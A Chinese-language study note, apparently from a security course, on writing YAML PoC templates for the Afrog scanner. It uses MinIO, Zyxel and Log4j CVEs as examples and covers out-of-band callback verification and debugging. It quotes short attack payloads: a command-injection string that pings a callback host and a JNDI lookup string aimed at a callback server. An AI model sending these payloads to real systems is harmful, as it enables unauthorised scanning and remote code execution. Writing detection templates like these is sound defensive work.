---
tags: [安全, 工具, 待核对]
---

# Afrog PoC 开发

Afrog PoC 开发是把一次漏洞验证要发的请求、判定回显的条件和反连证据，按 Afrog 的三段式 YAML 语法写成模板文件，交给扫描器加载运行；它解决的是不回显漏洞无法自动判定的问题。

## 三段结构：id/info、set/rules、expression

Afrog 用 Go 编写，PoC 覆盖 CVE、CNVD、默认口令、信息泄露、[[Web指纹识别|指纹]]识别、[[越权与未授权访问|未授权访问]]、[[文件下载与目录穿越|任意文件读取]]、命令执行等类型。教材认为它的语法是「前半截 [[Nuclei PoC 开发]]、后半截 [[Xray PoC 开发]]」的拼合，前两个工具的模板写过一遍之后基本可以直接上手。

- `id` 与 `info`：漏洞编号与元信息，`info.name`、`info.severity`、`info.author`、`info.links`、`info.verified`、`info.created` 对应扫描结果里显示的那几行；
- `set`：变量区，反连对象、随机数和 URL 片段在这里生成，用不到就整段删掉；
- `rules`：核心，`r0`、`r1` 每条规则一段 `request`（`method`、`path`、`headers`、`body`、`follow_redirects`）配一条 `expression`；
- 顶层 `expression: r0()`：声明哪几条规则命中才算漏洞，多规则时用逻辑组合。

改 `info` 里的作者、链接、名称都不影响检测；真正决定报不报的是 `request` 的构造与 `expression` 的判定，这部分写法与 [[YAML 模板匹配与提取]] 相通。

## 命令行：-t 指目标，-P 指模板

`afrog.exe -t <靶机> -P <poc>.yaml` 是最小调用形态：`-t` 接目标地址，`-P` 接模板路径，指向目录时加载目录下全部 PoC。调试时在命令里加 proxy 参数把流量导到 Burp，看实际发出的包是否与预期一致；拿一个不存在的目标扫不出结果，说明脚本本身没写错。

## 回显型：把状态码和响应关键字写进 expression

以 MinIO 集群模式信息泄露（CVE-2023-28432）为例，请求是 `POST /minio/bootstrap/v1/verify`，判定写成 `response.status == 200 && response.body.bcontains(b'MINIO_ROOT_PASSWORD')`，命中关键字即报漏洞，不需要任何外带配置。

两个坑要单独记：

- **`b` 前缀**。`bcontains` 的 `b` 表示字节串比较，与 `contains` 的普通字符串比较是两种接口；写错类型时 YAML 照样载入、扫描却一条不出。教材把这类现象归为「文件能加载 ≠ 功能可用」，排错先分这两层。
- **引号嵌套**。`body` 里本来含双引号时（JSON 报文常见），整串要用单引号包住，否则 YAML 会把它拆成多段参数与值，运行时直接报解析错误。

## 不回显 RCE：域名写死等于没有判定

Zyxel 防火墙命令注入（CVE-2022-30525）没有回显，做法是在注入点拼一条带外命令，如 `;ping -c 3 {{reverseURL}}`。若把 DNSLog 域名直接写死在 `body` 里，Afrog 只能确认 `response.status == 200`，无法知道请求有没有到达平台，工具不报漏洞，只能人工去平台翻记录——等于没有判定环节。

正解是把带外地址做成变量，由反连平台回传证据：

- `body` 里保留 `{{reverseURL}}` 占位，实际地址由 `set` 段注入；
- `expression` 改为 `reverse.wait(100)` 一类的等待判定，括号里的秒数是最大容忍时延；
- 平台在 `afrog-config.yaml` 里选型：CeYe 填注册后拿到的 API Key 与分配域名。

## JNDI 注入：路径里拼变量，reverse.jndi(5) 收口

以 Vulhub 的 CVE-2021-44228 靶场为例，请求路径本身带 JNDI 前缀：`/solr/admin/collections?action=${jndi:ldap://{{jndiURL}}}&wt=json`。模板三处联动：

1. `set` 里 `reverse: newJNDI()` 声明反连类型为 JNDI；
2. `jndiURL: reverse.url.host + reverse.url.path` 把平台下发的主机与路径拼成变量，再由 `{{jndiURL}}` 替换进 `path`；
3. `expression: reverse.jndi(5)` 等待平台侧收到 LDAP 请求。

本地起 JNDIMonitor 2.0.1，`-l 1389 -p 3456` 分别对应 LDAP 与 API 端口（监听地址另用 `-i` 指定），端口可改；`afrog-config.yaml` 里填服务器地址、LDAP 端口、API 端口三项，与启动参数保持一致。JNDI 本身的触发条件另见 [[JNDI 注入]]。

## 反连配置没开，官方 PoC 也扫不出来

这是整块内容最该记住的判断：把反连配置关掉后，拿官方自带的 Log4j2 PoC 扫同一个靶场同样扫不出。所以「官方有这个 PoC」不等于「能扫到」，判定链路依赖平台回传，配置缺一环就整条断掉。

推而广之，fastjson、Shiro 这类靠反连判定的漏洞在默认配置下都是盲区：漏洞真实存在 → 反连没开或两端没配对 → 扫描器无结果 → 误以为不存在。这类漏洞平时最容易被漏掉，也最需要先把 [[不回显带外通信]] 的通道打通。

## 排错顺序：先看包，再分语法与判定

1. **看包**：加 proxy 把流量导到 Burp，比对实际请求与能触发漏洞的请求是否一致，先排除构造问题；
2. **看载入**：解析报错多是引号与缩进问题，能正常加载只代表语法过关；
3. **看判定**：状态码对、关键字对、平台也有回连却仍不报，问题通常在 `expression` 写法或等待时长；
4. **看两端**：反连服务端与客户端同时用到的字段（认证字段、端口、域名）必须同步，任何一端漏改都表现为「收不到请求」；用 hosts 伪造域名时，工具会随机加一级子域，只解析主域名就判不出来，需真实域名加解析记录。

写 YAML 而不写 Python 脚本的理由也在这里：模板能直接放进工具目录随时加载，维护成本低；脚本一漏洞一文件，用的时候还得翻出来。

来源：第 103 天讲义；第 108 天视频笔记。相关：[[Xray PoC 开发]]、[[Nuclei PoC 开发]]、[[JNDI 注入]]、[[不回显带外通信]]

[[安全|返回安全]]

![[安全概念索引#检测规则与评估|专题导航]]
